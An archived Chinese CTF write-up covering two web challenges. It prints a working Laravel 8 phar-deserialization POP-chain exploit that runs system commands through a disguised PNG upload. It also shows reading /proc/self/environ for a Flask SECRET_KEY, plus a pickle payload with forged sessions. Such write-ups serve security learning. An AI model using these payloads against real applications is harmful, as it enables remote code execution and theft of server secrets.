---
title: 2021年虎符线下赛WEB
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/hufuctfweb
published_at: '2021-05-09'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- 虎符
summary: tinypng 题目提供了源代码，通过php artisan 命令，可以看到是Laravel 8.15框架 首先查看路由信息 先查看一下fileupload路由，可以发现文件上传时对内容进行了过滤，且只允许上传png 接着我们看image路由，进入ImageController，$source可控接着判断是否为png结...
license: 版权归原作者所有
content_hash: sha256:c2fdc9697d29703493cada2b6eb5300b8c437201ea4130e27188680d7a0ad065
---

> **原文标题**：2021年虎符线下赛WEB
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/hufuctfweb>
> **发布日期**：2021-05-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## tinypng[⌗](#tinypng)

题目提供了源代码，通过php artisan 命令，可以看到是Laravel 8.15框架

![](./images/01.webp)

首先查看路由信息

![](./images/02.webp)

先查看一下`fileupload`路由，可以发现文件上传时对内容进行了过滤，且只允许上传`png`

![](./images/03.webp)

接着我们看image路由，进入`ImageController`，`$source`可控接着判断是否为`png`结尾，如果为`png`结尾则传给`imgcompress`类。

![](./images/04.webp)

进入`imgcompress`类，`$this->src`为我们传入的`$source`

![](./images/05.webp)

接着又传递给`compressImg`类，调用了`openImg`方法

![](./images/06.webp)

将`$source`传递给了`getimagesize`，`getimagesize`可以触发`phar`反序列化

![](./images/07.webp)

现在只需要绕过文件上传内容检测即可，我们可以通过gzip的方式绕过。
从网上找一个Laravel 8的公开的反序列化POP链漏洞即可，如下给出我使用的exp。

```php
namespace Illuminate\Broadcasting {
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct($events, $event) {
            $this->events = $events;
            $this->event = $event;
        }
    }

    class BroadcastEvent {
        public $connection;
        public function __construct($connection) {
            $this->connection = $connection;
        }
    }
}

namespace Illuminate\Bus {
    class Dispatcher {
        protected $queueResolver;
        public function __construct($queueResolver){
            $this->queueResolver = $queueResolver;
        }
    }
}

namespace {
    $c = new Illuminate\Broadcasting\BroadcastEvent('whoami');
    $b = new Illuminate\Bus\Dispatcher('system');
    $a = new Illuminate\Broadcasting\PendingBroadcast($b, $c);
    #print(urlencode(serialize($a)));
    @unlink("phar.phar");
    $phar=new Phar("phar.phar");
    $phar->startBuffering();
    $phar->setStub('GIF89a'."__HALT_COMPILER();");
    $phar->setMetadata($a);
    $phar->addFromString("test.txt", "test");
    $phar->stopBuffering();
}

```

通过如上exp生成`phar`文件，使用`gzip`打包修改为png后缀

![](./images/08.webp)

上传文件

![](./images/09.webp)

访问`/image?image=phar://../storage/app/uploads/xx.png`，成功代码执行

![](./images/10.webp)

## Easyflask[⌗](#easyflask)

根据页面提示访问`/file?file=/app/source`可以获取到源代码

![](./images/11.webp)

把代码复制到本地编辑器，便于分析。可以看到`file`路由为文件读取，对后缀存在一定限制，但是也可以读取到部分文件。

![](./images/12.webp)

在代码头部发现SECRET_KEY存放在环境变量中

![](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/img/20210508120839.png)

我们可以通过读取/proc/self/environ文件，获得SECRET_KEY

![](./images/13.webp)

接着看admin路由存在pickle.loads，u参数可控那么就存在python反序列化漏洞（参考https://daolgts.github.io/2019/09/20/python%20pickle%E5%8F%8D%E5%BA%8F%E5%88%97%E6%BC%8F%E6%B4%9E/）

![](./images/14.webp)

编写并运行EXP脚本，获得一串BASE64

```import
import pickle
import os

class User(object):
    def __reduce__(self):
        a = "`cat /flag >/tmp/1.txt `"
        return (os.system,(a,))

u = pickle.dumps(User())
print(u)
bu = base64.b64encode(u)
print(bu)
```

接着通过获取到的KEY，使用脚本伪造FLASK的Session（https://github.com/noraj/flask-session-cookie-manager）
-s参数为SECRET_KEY，-t 参数为反序列化的内容

![](./images/15.webp)

通过生成出的Session访问/admin路径，返回500为成功

![](./images/16.webp)

接着进行文件读取获得flag

![](./images/17.webp)
